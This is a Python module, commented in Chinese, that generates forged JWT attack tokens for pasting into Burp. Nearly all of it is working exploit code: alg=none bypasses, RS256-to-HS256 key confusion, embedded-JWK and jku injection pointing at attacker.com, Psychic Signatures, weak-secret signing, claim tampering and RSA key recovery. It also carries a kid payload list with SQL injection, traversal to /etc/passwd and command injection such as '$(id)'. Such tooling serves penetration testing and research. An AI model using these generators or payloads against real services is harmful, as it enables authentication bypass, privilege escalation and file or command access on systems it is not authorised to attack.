"""JWT 漏洞验证 Payload 生成器.

输出可直接复制到 Repeater/Intruder 的 Token 列表.

包含的攻击:
- CVE-2015-9235 alg=none 绕过 (none/None/NoNe/NONE)
- 未验证签名攻击 (NoVerify)
- CVE-2016-10555 RS256 -> HS256 公钥混淆
- CVE-2018-0114 JWKS 公钥注入 (伪造密钥)
- CVE-2020-28042 空签名
- kid SQL 注入 / 路径遍历 / 命令注入
- jku / x5u 远端密钥注入
- 过期/未生效/无限期 claim 滥用
- Header 注入检测 (任何非 alg/typ 字段都提示)
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import os
import secrets
import time
import uuid
from dataclasses import dataclass
from math import gcd
from typing import Any, Dict, List, Optional, Tuple

import jwt as pyjwt
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec, padding, rsa

from jwt_codec import (
    SUPPORTED_ALGS,
    _b64url_encode,
    _b64url_decode,
    encode_secret,
    pretty_json,
    split_token,
    decode_segment,
)


# ====================================================================
#                          数据模型
# ====================================================================

@dataclass
class VulnResult:
    title: str
    cve: str
    description: str
    token: str
    extra: Dict[str, Any]

    def as_text(self) -> str:
        lines = [
            f"[+] {self.title} ({self.cve})",
            f"    说明: {self.description}",
            f"    Token: {self.token}",
        ]
        if self.extra:
            for k, v in self.extra.items():
                lines.append(f"    {k}: {v}")
        return "\n".join(lines)


# ====================================================================
#                        工具函数
# ====================================================================

def _split(token: str) -> Tuple[str, str, str]:
    return split_token(token)


def _make_segment(obj: Any) -> str:
    return _b64url_encode(json.dumps(obj, separators=(",", ":"), ensure_ascii=False))


def _dump_text(text: str) -> str:
    return pretty_json(text)


def _normalize_payload(token: str) -> Tuple[str, str, str, Dict[str, Any]]:
    h_b64, p_b64, s_b64 = _split(token)
    payload_text = decode_segment(p_b64)
    try:
        payload_obj = json.loads(payload_text) if payload_text else {}
    except Exception:
        payload_obj = {}
    return h_b64, p_b64, s_b64, payload_obj


def _normalize_header(token: str) -> Dict[str, Any]:
    h_b64, _, _ = _split(token)
    raw = decode_segment(h_b64)
    try:
        return json.loads(raw)
    except Exception:
        return {}


def _strip_alg_typ(token: str) -> Tuple[Dict[str, Any], Dict[str, Any]]:
    return _normalize_header(token), _normalize_payload(token)[3]


def _resolve_parts(token: str, base_header: Optional[Dict[str, Any]] = None,
                   payload: Optional[Dict[str, Any]] = None) -> Tuple[Dict[str, Any], Dict[str, Any]]:
    """统一决定攻击用的 header / payload 来源.

    优先使用调用方 (UI 右侧编辑器) 提供的当前内容, **整体替换**;
    对应位置为 None 时才回退解析原 token — 保证"编辑器里改了什么就生成什么".
    """
    if base_header is None:
        base_header = _normalize_header(token)
    if payload is None:
        payload = _normalize_payload(token)[3]
    return base_header, payload


def _freshen_exp(payload: Dict[str, Any]) -> Tuple[Dict[str, Any], Optional[str]]:
    """自签名攻击专用: exp 已过期时自动续期为 now+1h.

    自签名攻击 (jwk/jku/x5c/kid/RS→HS/Psychic 等) 用攻击者自己的密钥签名,
    服务端验签通过后仍会校验时间声明 — 很多服务的 token 只有
    1 小时有效期, 过期后任何攻击都会失败, 所以这里自动续期.

    返回 (payload, note): note 为 None 表示未改动, 否则是需要提示用户的说明.
    """
    exp = payload.get("exp")
    now = int(time.time())
    if isinstance(exp, (int, float)) and exp < now + 600:   # 已过期或 10 分钟内到期
        new_exp = now + 3600
        payload = dict(payload)
        payload["exp"] = new_exp
        state = "已过期" if exp < now else "即将过期"
        return payload, f"原 exp={int(exp)} {state}, 自动续期为 {new_exp}"
    return payload, None


# ====================================================================
#                       漏洞 1 — alg=none 绕过 (CVE-2015-9235)
# ====================================================================

def alg_none_variants(token: str, base_header: Optional[Dict[str, Any]] = None,
                      payload: Optional[Dict[str, Any]] = None) -> List[VulnResult]:
    """生成 alg=none/None/NoNe/NONE 四种 bypass Token.

    base_header / payload 优先取 UI 右侧编辑器的当前内容 (整体替换),
    为空时回退解析原 token.
    """
    header, payload = _resolve_parts(token, base_header, payload)

    results: List[VulnResult] = []
    for alg_value in ("none", "None", "NoNe", "NONE"):
        new_header = dict(header)
        new_header["alg"] = alg_value
        # 清理 jwk/kid 等参数以免触发额外校验
        new_header.pop("jwk", None)
        new_header.pop("jku", None)
        new_header.pop("x5u", None)
        new_header.pop("kid", None)
        token_str = _make_segment(new_header) + "." + _make_segment(payload) + "."
        results.append(VulnResult(
            title=f"alg={alg_value} (CVE-2015-9235)",
            cve="CVE-2015-9235",
            description="将 alg 改为 none 尝试绕过签名校验",
            token=token_str,
            extra={"header": new_header},
        ))
    return results


# ====================================================================
#                       漏洞 2 — 未验证签名 (NoVerify)
# ====================================================================

def no_verify_attack(token: str, base_header: Optional[Dict[str, Any]] = None,
                     payload: Optional[Dict[str, Any]] = None) -> VulnResult:
    """保留旧签名, Header/Payload 取编辑器当前内容, 验证后端是否在校验签名."""
    h_b64, _, s_b64 = _split(token)
    header, payload = _resolve_parts(token, base_header, payload)
    h_seg = _make_segment(header) if base_header is not None else h_b64
    new_token = h_seg + "." + _make_segment(payload) + "." + s_b64
    return VulnResult(
        title="未验证签名攻击",
        cve="N/A",
        description="保留原 Signature, Header/Payload 取右侧编辑器内容 (为空回退原 token), 部分实现不会校验签名",
        token=new_token,
        extra={"payload": payload},
    )


def payload_only_tamper(token: str, new_payload: Dict[str, Any],
                        base_header: Optional[Dict[str, Any]] = None) -> VulnResult:
    """只替换中间 Payload 段 — Signature 保持原样, Header 取编辑器内容 (为空回退原 token).

    适用于"我不知道密钥, 只能改 Payload" 的场景:
    - 若后端不校验签名, 直接生效.
    - 若后端校验签名, 会因为签名不匹配而失败, 但这本身就是探测手段.
    """
    h_b64, _, s_b64 = _split(token)
    h_seg = _make_segment(base_header) if base_header is not None else h_b64
    new_token = h_seg + "." + _make_segment(new_payload) + "." + s_b64
    return VulnResult(
        title="只改 Payload (中间段)",
        cve="payload tamper",
        description="保留 Header 和 Signature, 仅替换中间 Payload 段",
        token=new_token,
        extra={"payload": new_payload},
    )


# ====================================================================
#                       漏洞 3 — RS256 -> HS256 公钥混淆 (CVE-2016-10555)
# ====================================================================

def rs_to_hs_confusion(token: str, public_key_text: Optional[str] = None,
                       base_header: Optional[Dict[str, Any]] = None,
                       payload: Optional[Dict[str, Any]] = None) -> Optional[VulnResult]:
    """将 RS256 token 改为 HS256, 用 PEM 公钥作为 HMAC 密钥重签.

    base_header / payload 优先取 UI 右侧编辑器的当前内容 (整体替换).
    """
    header, payload = _resolve_parts(token, base_header, payload)
    if header.get("alg", "").upper() not in ("RS256", "RS384", "RS512"):
        return VulnResult(
            title="RS256 -> HS256 混淆 (CVE-2016-10555)",
            cve="CVE-2016-10555",
            description="当前 JWT 不是 RS 系列, 跳过 (仅做提示)",
            token=token,
            extra={"reason": "header alg 不是 RS* 系列"},
        )

    if not public_key_text:
        return VulnResult(
            title="RS256 -> HS256 混淆 (CVE-2016-10555)",
            cve="CVE-2016-10555",
            description="未提供公钥 PEM, 请在右侧 Secret 输入公钥或选择 PEM 文件",
            token=token,
            extra={"reason": "缺少公钥"},
        )

    payload, exp_note = _freshen_exp(payload)
    new_header = dict(header)
    new_header["alg"] = "HS256"       # 只改 alg, 保留原 kid 等字段 (对齐 Burp 行为)
    new_header.pop("jwk", None)
    new_header.pop("jku", None)
    new_header.pop("x5u", None)

    h_seg = _make_segment(new_header)
    p_seg = _make_segment(payload)
    signing_input = (h_seg + "." + p_seg).encode("ascii")
    sig = hmac.new(public_key_text.encode("utf-8"), signing_input, hashlib.sha256).digest()
    token_str = signing_input.decode("ascii") + "." + _b64url_encode(sig)
    extra: Dict[str, Any] = {"using_public_key_bytes": len(public_key_text)}
    if exp_note:
        extra["exp"] = exp_note
    return VulnResult(
        title="RS256 -> HS256 混淆 (CVE-2016-10555)",
        cve="CVE-2016-10555",
        description="将 alg 改为 HS256, 用公钥作为 HMAC 密钥",
        token=token_str,
        extra=extra,
    )


# ====================================================================
#                       漏洞 4 — JWKS 公钥注入 (CVE-2018-0114)
# ====================================================================

def jwks_injection(token: str, base_header: Optional[Dict[str, Any]] = None,
                   payload: Optional[Dict[str, Any]] = None) -> List[VulnResult]:
    """生成一对临时 RSA 密钥, 把公钥 jwk 注入 Header, 构造自验签 token.

    与 Burp JWT Editor 的 Embedded JWK 攻击对齐: 保留原 header 的全部字段
    (包括 kid), 仅追加 jwk; base_header / payload 优先取 UI 右侧编辑器当前内容.
    自签名攻击, exp 过期时自动续期 (备注列会注明).
    """
    priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    pub = priv.public_key().public_numbers()
    n_b64 = _b64url_encode(pub.n.to_bytes((pub.n.bit_length() + 7) // 8, "big"))
    e_b64 = _b64url_encode(pub.e.to_bytes((pub.e.bit_length() + 7) // 8, "big"))

    header, payload = _resolve_parts(token, base_header, payload)
    payload, exp_note = _freshen_exp(payload)
    header_obj = dict(header)
    header_obj["alg"] = "RS256"
    header_obj.pop("jku", None)
    header_obj.pop("x5u", None)
    header_obj["jwk"] = {
        "kty": "RSA",
        "kid": "attacker@example.com",
        "use": "sig",
        "n": n_b64,
        "e": e_b64,
    }
    h_seg = _make_segment(header_obj)
    p_seg = _make_segment(payload)
    signing_input = (h_seg + "." + p_seg).encode("ascii")
    sig = priv.sign(signing_input, padding.PKCS1v15(), hashes.SHA256())
    token_str = signing_input.decode("ascii") + "." + _b64url_encode(sig)
    extra: Dict[str, Any] = {"generated_kid": "attacker@example.com"}
    if exp_note:
        extra["exp"] = exp_note
    return [VulnResult(
        title="JWKS 公钥注入 (CVE-2018-0114)",
        cve="CVE-2018-0114",
        description="伪造 jwk 字段, 让服务器用攻击者公钥验证签名 (保留原 header 字段)",
        token=token_str,
        extra=extra,
    )]


# ====================================================================
#                       漏洞 5 — 空签名 (CVE-2020-28042)
# ====================================================================

def null_signature(token: str, base_header: Optional[Dict[str, Any]] = None,
                   payload: Optional[Dict[str, Any]] = None) -> VulnResult:
    """签名段留空. Header/Payload 优先取 UI 右侧编辑器的当前内容 (整体替换)."""
    h_b64, _, _ = _split(token)
    header, payload = _resolve_parts(token, base_header, payload)
    h_seg = _make_segment(header) if base_header is not None else h_b64
    token_str = h_seg + "." + _make_segment(payload) + "."
    return VulnResult(
        title="空签名 (CVE-2020-28042)",
        cve="CVE-2020-28042",
        description="签名段为空, 部分解析器会直接放行",
        token=token_str,
        extra={"payload": payload},
    )


# ====================================================================
#                       漏洞 6 — kid 注入 (SQLi / 路径 / 命令)
# ====================================================================

KID_INJECTION_TEMPLATES: List[Tuple[str, str, str]] = [
    # SQL 注入
    ("kid SQL 注入 (UNION)", "sql", "1' UNION SELECT 'attacker' -- "),
    ("kid SQL 注入 (OR)", "sql", "' OR '1'='1"),
    ("kid SQL 注入 (SLEEP)", "sql", "1' OR SLEEP(5)--"),
    # 路径穿越 (9 级 ../ — 对接空文件型服务端, 如读 /dev/null 配空密钥签名)
    ("kid 路径遍历 (/etc/passwd)", "path", "../../../../../../../../../etc/passwd"),
    ("kid 路径遍历 (/dev/null)", "path", "../../../../../../../../../dev/null"),
    ("kid 路径遍历 (/proc/self/environ)", "path", "/proc/self/environ"),
    ("kid 绝对路径 win (win.ini)", "path", "C:/Windows/win.ini"),
    ("kid 绝对路径 win (hosts)", "path", "C:/Windows/System32/drivers/etc/hosts"),
    # 命令注入
    ("kid 命令注入 (whoami)", "cmd", "|whoami"),
    ("kid 命令注入 (id)", "cmd", "$(id)"),
    ("kid 命令注入 (cat hosts)", "cmd", ";cat /etc/hosts"),
    ("kid 命令注入 (PowerShell)", "cmd", "|powershell whoami"),
    # 空 / 占位
    ("kid 空字符串", "empty", ""),
    ("kid 全 0", "empty", "0"),
    ("kid NULL", "empty", "null"),
]


def kid_injection(token: str, secret: str = "",
                  base_header: Optional[Dict[str, Any]] = None,
                  payload: Optional[Dict[str, Any]] = None) -> List[VulnResult]:
    """构造 kid 注入 header, 用于探测后端在 kid 上是否存在漏洞.

    base_header / payload 优先取 UI 右侧编辑器的当前内容 (整体替换).
    """
    header, payload = _resolve_parts(token, base_header, payload)
    payload, exp_note = _freshen_exp(payload)
    results: List[VulnResult] = []
    for title, kind, kid_val in KID_INJECTION_TEMPLATES:
        new_header = dict(header)
        new_header["alg"] = "HS256"
        new_header["kid"] = kid_val
        new_header.pop("jwk", None)
        new_header.pop("jku", None)
        new_header.pop("x5u", None)
        h_seg = _make_segment(new_header)
        p_seg = _make_segment(payload)
        # kid 注入往往配合空密钥 / attacker 控制的字符串
        secret_for_sign = ""
        if kind == "sql" and "UNION" in kid_val.upper():
            secret_for_sign = "attacker"
        signing_input = (h_seg + "." + p_seg).encode("ascii")
        sig = hmac.new(secret_for_sign.encode("utf-8"), signing_input, hashlib.sha256).digest()
        token_str = signing_input.decode("ascii") + "." + _b64url_encode(sig)
        extra: Dict[str, Any] = {"kid": kid_val}
        if exp_note:
            extra["exp"] = exp_note
        results.append(VulnResult(
            title=title,
            cve="kid injection",
            description="尝试通过 kid 字段进行注入/命令执行/路径穿越",
            token=token_str,
            extra=extra,
        ))
    return results


# ====================================================================
#                       漏洞 7 — jku 远端密钥注入
# ====================================================================

def jku_injection(token: str, attacker_url: str = "https://attacker.com/jwks.json",
                  base_header: Optional[Dict[str, Any]] = None,
                  payload: Optional[Dict[str, Any]] = None) -> VulnResult:
    """jku 远端密钥注入 — 需要你把自己的 JWKS 托管到你能控制的服务器.

    攻击链:
      1. 生成一对临时 RSA 密钥, 构造公钥 JWKS (含 kid) — 需要你托管到你自己的服务器;
      2. header.jku 指向你的服务器, header.kid 设为该密钥的 kid;
      3. 用私钥对 (编辑器里的) payload 重签.
    服务端收到 token 后按 jku 去你的服务器拉 JWKS, 用 kid 匹配到公钥验签 → 绕过.

    **关键**: extra["jwks"] 就是你必须托管的完整 JWKS JSON.
    kid 已在 header 与 JWKS 中自动对齐. payload/header 优先取右侧编辑器内容.
    """
    priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    pub = priv.public_key().public_numbers()
    n_b64 = _b64url_encode(pub.n.to_bytes((pub.n.bit_length() + 7) // 8, "big"))
    e_b64 = _b64url_encode(pub.e.to_bytes((pub.e.bit_length() + 7) // 8, "big"))
    kid = str(uuid.uuid4())

    header, payload = _resolve_parts(token, base_header, payload)
    payload, exp_note = _freshen_exp(payload)

    # 需托管到攻击服务器的公钥 JWKS (只放公钥字段, 不泄露私钥)
    jwks = {
        "keys": [{
            "kty": "RSA",
            "use": "sig",
            "alg": "RS256",
            "kid": kid,
            "n": n_b64,
            "e": e_b64,
        }]
    }

    header_obj = dict(header)
    header_obj["alg"] = "RS256"
    header_obj["kid"] = kid
    header_obj["jku"] = attacker_url
    for k in ("jwk", "x5u", "x5c"):      # 清理可能干扰的其它密钥指示字段
        header_obj.pop(k, None)

    h_seg = _make_segment(header_obj)
    p_seg = _make_segment(payload)
    signing_input = (h_seg + "." + p_seg).encode("ascii")
    sig = priv.sign(signing_input, padding.PKCS1v15(), hashes.SHA256())
    token_str = signing_input.decode("ascii") + "." + _b64url_encode(sig)

    extra: Dict[str, Any] = {
        "jku": attacker_url,
        "kid": kid,
        "jwks": json.dumps(jwks, ensure_ascii=False),   # 托管到攻击服务器的内容
    }
    if exp_note:
        extra["exp"] = exp_note
    return VulnResult(
        title="jku 远端密钥注入",
        cve="jku injection",
        description="jku 指向攻击服务器并托管自有 JWKS, header.kid 已对齐, 私钥重签",
        token=token_str,
        extra=extra,
    )


# ====================================================================
#                  漏洞 7b — x5c / x5t / x5u # / x5a 注入
# ====================================================================

def x5c_x5t_injection(token: str, payload: Optional[Dict[str, Any]] = None) -> List[VulnResult]:
    """生成 x5c / x5t / x5t#S256 / x5a 注入攻击, 自签证书并塞进 Header.

    payload 优先取 UI 右侧编辑器的当前内容 (整体替换).
    """
    priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    pub = priv.public_key().public_numbers()
    n_b64 = _b64url_encode(pub.n.to_bytes((pub.n.bit_length() + 7) // 8, "big"))
    e_b64 = _b64url_encode(pub.e.to_bytes((pub.e.bit_length() + 7) // 8, "big"))
    _, payload = _resolve_parts(token, payload=payload)
    payload, exp_note = _freshen_exp(payload)

    # 自签 "证书" — 这里只是占位 DER, 真实场景需要 openssl 生成. 我们用 SHA-256 over 公钥作为 DER placeholder.
    cert_der = hashlib.sha256(n_b64.encode()).digest()  # 伪证书占位

    results: List[VulnResult] = []

    # x5c: 证书链 (Base64 数组)
    header_x5c = {
        "alg": "RS256", "typ": "JWT",
        "x5c": [_b64url_encode(cert_der)],
    }
    results.append(_sign_with_header(header_x5c, payload, priv, "x5c 证书链注入"))

    # x5t: 证书 SHA-1 指纹
    import hashlib as _hl
    sha1 = _hl.sha1(cert_der).digest()
    header_x5t = {
        "alg": "RS256", "typ": "JWT",
        "x5t": _b64url_encode(sha1),
    }
    results.append(_sign_with_header(header_x5t, payload, priv, "x5t 指纹注入"))

    # x5t#S256: 证书 SHA-256 指纹
    sha256 = _hl.sha256(cert_der).digest()
    header_x5t256 = {
        "alg": "RS256", "typ": "JWT",
        "x5t#S256": _b64url_encode(sha256),
    }
    results.append(_sign_with_header(header_x5t256, payload, priv, "x5t#S256 注入"))

    # jwk 重新塞一次 (作为完整自签密钥)
    header_jwk = {
        "alg": "RS256", "typ": "JWT",
        "jwk": {
            "kty": "RSA", "kid": "attacker@example.com",
            "use": "sig", "n": n_b64, "e": e_b64,
        },
    }
    results.append(_sign_with_header(header_jwk, payload, priv, "jwk 自签公钥注入"))

    if exp_note:
        for r in results:
            r.extra["exp"] = exp_note
    return results


def _sign_with_header(header_obj: Dict[str, Any], payload: Any,
                       priv: Any, title: str) -> VulnResult:
    """用给定的 header 和 payload 签名 (RS256), 包装为 VulnResult."""
    h_seg = _make_segment(header_obj)
    p_seg = _make_segment(payload)
    signing_input = (h_seg + "." + p_seg).encode("ascii")
    sig = priv.sign(signing_input, padding.PKCS1v15(), hashes.SHA256())
    token_str = signing_input.decode("ascii") + "." + _b64url_encode(sig)
    return VulnResult(
        title=title,
        cve="x5c/x5t",
        description=f"注入自签 {', '.join(k for k in header_obj.keys() if k not in ('alg','typ'))}",
        token=token_str,
        extra={k: (v if not isinstance(v, bytes) else "(binary)") for k, v in header_obj.items() if k not in ("alg", "typ")},
    )


# ====================================================================
#                  漏洞 7c — Psychic Signatures (CVE-2022-21449)
# ====================================================================

def psychic_signatures(token: str, payload: Optional[Dict[str, Any]] = None) -> List[VulnResult]:
    """CVE-2022-21449: 利用 Java 15-17 ECDSA 实现缺陷, ES256/384/512 签名全 0 即可通过校验.

    Java 15-17 的 ECDSA 实现对 r/s=0 的签名会错误返回 true, 而 PyJWT 等 Python 库无法复现此 bug,
    所以靶场必须用 Java 后端才能复现. 我们生成全 0 的 ES* 签名 token, 用于直接灌进 Java 靶场.

    payload 优先取 UI 右侧编辑器的当前内容 (整体替换), exp 过期时自动续期.
    """
    _, payload = _resolve_parts(token, payload=payload)
    payload, exp_note = _freshen_exp(payload)
    results: List[VulnResult] = []
    # ES256 签名长度 64 字节 = 32 (r) + 32 (s); 全 0
    for alg_name, sig_len in (("ES256", 64), ("ES384", 96), ("ES512", 132)):
        header = {"alg": alg_name, "typ": "JWT"}
        h_seg = _make_segment(header)
        p_seg = _make_segment(payload)
        token_str = h_seg + "." + p_seg + "." + _b64url_encode(b"\x00" * sig_len)
        extra: Dict[str, Any] = {"alg": alg_name, "sig_len": sig_len}
        if exp_note:
            extra["exp"] = exp_note
        results.append(VulnResult(
            title=f"Psychic Sig {alg_name} (CVE-2022-21449)",
            cve="CVE-2022-21449",
            description=f"Java 15-17 ECDSA 实现缺陷, {alg_name} 签名全 0 即可通过校验",
            token=token_str,
            extra=extra,
        ))
    return results


# ====================================================================
#           漏洞 7d — alg=none + 自定义 Payload + 空签名 组合
# ====================================================================

def alg_none_admin_combo(token: str, custom_payload: Optional[Dict[str, Any]] = None) -> VulnResult:
    """一键组合: alg=none + 自定义 payload + 空签名段.

    这是最经典的 "所有漏洞都打开了" 越权 payload, 直接灌进 /api/admin 等端点即可.

    Args:
        token: 原始 token, 仅在未提供 custom_payload 时回退读取其 payload.
        custom_payload: 自定义 payload — **原样使用**, 不做任何隐藏字段注入;
            为 None 时回退到原 token 的 payload.
    """
    _, new_payload = _resolve_parts(token, payload=custom_payload)
    header = {"alg": "none", "typ": "JWT"}
    h_seg = _make_segment(header)
    p_seg = _make_segment(new_payload)
    token_str = h_seg + "." + p_seg + "."   # 签名段为空
    return VulnResult(
        title="alg=none + 自定义 Payload + 空签名",
        cve="combo",
        description="alg=none 绕过签名校验 + 右侧编辑器自定义 Payload (原样使用) + 空签名段",
        token=token_str,
        extra={"payload": new_payload},
    )


# ====================================================================
#           漏洞 7e — 共模攻击: 从两个签名恢复 RSA 公钥
# ====================================================================

# PKCS#1 v1.5 的 SHA-256 DigestInfo 前缀 (DER)
_SHA256_DIGEST_INFO = bytes.fromhex("3031300d060960864801650304020105000420")
_SMALL_PRIMES = (2, 3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47)


def _emsa_pkcs1v15_sha256(digest: bytes, k: int) -> Optional[bytes]:
    """构造 EMSA-PKCS1-v1_5 编码 (SHA-256), 模数字节长度 k."""
    t = _SHA256_DIGEST_INFO + digest
    ps = k - len(t) - 3
    if ps < 8:
        return None
    return b"\x00\x01" + b"\xff" * ps + b"\x00" + t


def common_modulus_candidates(token1: str, token2: str,
                     e_values: Tuple[int, ...] = (3, 5, 17, 65537)) -> List[Dict[str, Any]]:
    """共模攻击: 从同一私钥签发的两个 RS256 token 恢复候选公钥.

    原理: RSASSA-PKCS1-v1_5 满足
        s^e ≡ EMSA(SHA256(m)) (mod n)
    两个签名给出两个等式, EM 可以完整构造, 于是
        n = gcd(s1^e - EM1, s2^e - EM2)
    适用于公钥不公开、但能拿到同一私钥签发的两个 token 的场景: 先恢复公钥,
    再走 RS->HS 混淆. 返回候选列表 [{"pem","e","bits"}],
    每个候选都已通过 token1 的真实签名校验.

    对生产大小 RSA (1024+ bit、e=65537), 纯 Python 大数 GCD 算得极慢 —
    强烈推荐安装 gmpy2 并使用 vulns_optimized.common_modulus_fast (30-60 秒).
    """
    h1, p1, s1 = _split(token1)
    h2, p2, s2 = _split(token2)
    msg1 = (h1 + "." + p1).encode("ascii")
    msg2 = (h2 + "." + p2).encode("ascii")
    sig1, sig2 = _b64url_decode(s1), _b64url_decode(s2)
    if len(sig1) != len(sig2):
        return []
    k = len(sig1)
    em1 = _emsa_pkcs1v15_sha256(hashlib.sha256(msg1).digest(), k)
    em2 = _emsa_pkcs1v15_sha256(hashlib.sha256(msg2).digest(), k)
    if em1 is None or em2 is None:
        return []
    s1_int, s2_int = int.from_bytes(sig1, "big"), int.from_bytes(sig2, "big")
    em1_int, em2_int = int.from_bytes(em1, "big"), int.from_bytes(em2, "big")

    candidates: List[Dict[str, Any]] = []
    seen: set = set()
    for e in e_values:
        n = gcd(s1_int ** e - em1_int, s2_int ** e - em2_int)
        if n <= 1:
            continue
        # gcd 结果可能是 n 的小倍数, 逐步除小因子并用真实签名校验
        pub = None
        for _ in range(64):
            try:
                cand = rsa.RSAPublicNumbers(e, n).public_key()
                cand.verify(sig1, msg1, padding.PKCS1v15(), hashes.SHA256())
                pub = cand
                break
            except Exception:
                divided = False
                for p in _SMALL_PRIMES:
                    if n % p == 0:
                        n //= p
                        divided = True
                        break
                if not divided:
                    break
        if pub is None or n in seen:
            continue
        seen.add(n)
        pem = pub.public_bytes(serialization.Encoding.PEM,
                               serialization.PublicFormat.SubjectPublicKeyInfo).decode("utf-8")
        candidates.append({"pem": pem, "e": e, "bits": n.bit_length()})
    return candidates


# ====================================================================
#           漏洞 7f — 时间 Claim 快速绕过 (一键永久/过去)
# ====================================================================

def time_claim_bypass(token: str, base_header: Optional[Dict[str, Any]] = None,
                      payload: Optional[Dict[str, Any]] = None) -> List[VulnResult]:
    """一键生成多种时间 Claim 绕过变体.

    包括 exp=永久 (2099), exp=过期, nbf=过去, 删除 exp, 删除 nbf, 删除 iat.

    base_header / payload 优先取 UI 右侧编辑器的当前内容 (整体替换).
    """
    h_b64, _, s_b64 = _split(token)
    header, payload = _resolve_parts(token, base_header, payload)
    h_seg = _make_segment(header) if base_header is not None else h_b64
    now = int(time.time())
    scenarios = [
        ("exp=永久 (2099)",       dict(payload, exp=4070880000)),
        ("exp=未来 100 年",       dict(payload, exp=now + 100*365*86400)),
        ("exp 已过期",            dict(payload, exp=now - 3600)),
        ("nbf=过去 (1980)",       dict(payload, nbf=315532800)),
        ("nbf=未来 10 年",        dict(payload, nbf=now + 10*365*86400)),
        ("iat=未来 (伪造签发时间)", dict(payload, iat=now + 3600)),
        ("删除 exp",              {k: v for k, v in payload.items() if k != "exp"}),
        ("删除 nbf",              {k: v for k, v in payload.items() if k != "nbf"}),
        ("删除 iat",              {k: v for k, v in payload.items() if k != "iat"}),
        ("删除 exp+nbf+iat",      {k: v for k, v in payload.items() if k not in ("exp", "nbf", "iat")}),
    ]
    results: List[VulnResult] = []
    for title, new_payload in scenarios:
        # 保留原签名, 探测后端是否严格校验
        token_str = h_seg + "." + _make_segment(new_payload) + "." + s_b64
        results.append(VulnResult(
            title=title,
            cve="time claim bypass",
            description="保留原 header/签名, 篡改时间 claim",
            token=token_str,
            extra={"payload_keys": list(new_payload.keys())},
        ))
    return results


# ====================================================================
#                       漏洞 8 — Claim 滥用 (过期 / 未生效 / 无 nbf)
# ====================================================================

def claim_abuse(token: str, base_header: Optional[Dict[str, Any]] = None,
                payload: Optional[Dict[str, Any]] = None) -> List[VulnResult]:
    """篡改 exp/nbf/iat 等时间字段, 用于探测时间窗口滥用.

    base_header / payload 优先取 UI 右侧编辑器的当前内容 (整体替换).
    """
    header, base_payload = _resolve_parts(token, base_header, payload)
    h_b64, _, s_b64 = _split(token)
    h_seg = _make_segment(header) if base_header is not None else h_b64
    now = int(time.time())
    scenarios = [
        ("exp=2099 (长期)", dict(base_payload, exp=4070880000)),
        ("exp 已过期", dict(base_payload, exp=now - 3600)),
        ("nbf 未来", dict(base_payload, nbf=now + 3600)),
        ("删除 exp", {k: v for k, v in base_payload.items() if k != "exp"}),
        ("删除 nbf", {k: v for k, v in base_payload.items() if k != "nbf"}),
    ]
    results: List[VulnResult] = []
    for title, new_payload in scenarios:
        # 这里保留原签名, 探测后端是否仍接受过期 token
        token_str = h_seg + "." + _make_segment(new_payload) + "." + s_b64
        results.append(VulnResult(
            title=title,
            cve="Claim abuse",
            description="通过篡改 exp / nbf 探测时间相关 claim 是否被严格校验",
            token=token_str,
            extra={"payload": new_payload},
        ))
    return results


# ====================================================================
#                       漏洞 9 — 弱签名 (空密钥 / 空 secret)
# ====================================================================

def weak_signature(token: str, payload: Optional[Dict[str, Any]] = None) -> List[VulnResult]:
    """测试空密钥 / 极弱密钥生成的签名.

    payload 优先取 UI 右侧编辑器的当前内容 (整体替换).
    """
    _, payload = _resolve_parts(token, payload=payload)
    results: List[VulnResult] = []
    for weak_secret in ("", " ", "secret", "password", "key", "123456", "your-256-bit-secret"):
        header = {"alg": "HS256", "typ": "JWT"}
        h_seg = _make_segment(header)
        p_seg = _make_segment(payload)
        signing_input = (h_seg + "." + p_seg).encode("ascii")
        sig = hmac.new(weak_secret.encode("utf-8"), signing_input, hashlib.sha256).digest()
        token_str = signing_input.decode("ascii") + "." + _b64url_encode(sig)
        results.append(VulnResult(
            title=f"弱密钥签名 (\"{weak_secret}\")",
            cve="weak secret",
            description="使用常见弱密钥生成签名, 用于字典爆破后的快速验证",
            token=token_str,
            extra={"secret": weak_secret},
        ))
    return results


# ====================================================================
#                       Header 注入点检测
# ====================================================================

def header_injection_hints(token: str, base_header: Optional[Dict[str, Any]] = None) -> List[VulnResult]:
    """检测 Header 中是否存在非常规字段, 给出手动分析提示.

    base_header 优先取 UI 右侧编辑器的当前内容.
    """
    header = base_header if base_header is not None else _normalize_header(token)
    risky_fields = [k for k in header.keys() if k not in ("alg", "typ")]
    if not risky_fields:
        return []
    return [VulnResult(
        title="Header 非标准字段",
        cve="N/A",
        description=f"检测到额外字段: {', '.join(risky_fields)} — 可能存在 KID/JKU/JWK/X5U 等注入点",
        token=token,
        extra={"fields": risky_fields},
    )]


# ====================================================================
#                       一键全扫描 (按钮 "全漏洞检测")
# ====================================================================

def run_all(token: str, public_key_pem: Optional[str] = None,
            base_header: Optional[Dict[str, Any]] = None,
            payload: Optional[Dict[str, Any]] = None) -> List[VulnResult]:
    """一键执行所有漏洞检测.

    base_header / payload 优先取 UI 右侧编辑器的当前内容 (整体替换),
    为空时各生成器自行回退解析原 token.
    """
    results: List[VulnResult] = []
    results.extend(header_injection_hints(token, base_header))
    results.extend(alg_none_variants(token, base_header, payload))
    results.append(no_verify_attack(token, base_header, payload))
    results.append(alg_none_admin_combo(token, payload))
    if public_key_pem:   # RS→HS 需要公钥, 未提供则跳过 (属手动攻击)
        rs = rs_to_hs_confusion(token, public_key_pem, base_header, payload)
        if rs:
            results.append(rs)
    results.extend(jwks_injection(token, base_header, payload))
    results.extend(x5c_x5t_injection(token, payload))
    results.extend(psychic_signatures(token, payload))
    results.append(null_signature(token, base_header, payload))
    results.extend(kid_injection(token, base_header=base_header, payload=payload))
    results.extend(time_claim_bypass(token, base_header, payload))  # 保留更全的版本
    # 注意: jku / RS→HS(无公钥) / 共模攻击 需要额外输入, 请用中间面板"手动攻击"组的按钮
    return results


# ====================================================================
#                       结果保存 (Fuzz 文件)
# ====================================================================

def save_results_to_fuzz(results: List[VulnResult], path: str) -> int:
    """将所有攻击 Token 写入 fuzz 文件, 返回写入条数."""
    lines: List[str] = []
    for r in results:
        lines.append(f"# {r.title} ({r.cve})")
        lines.append(r.token)
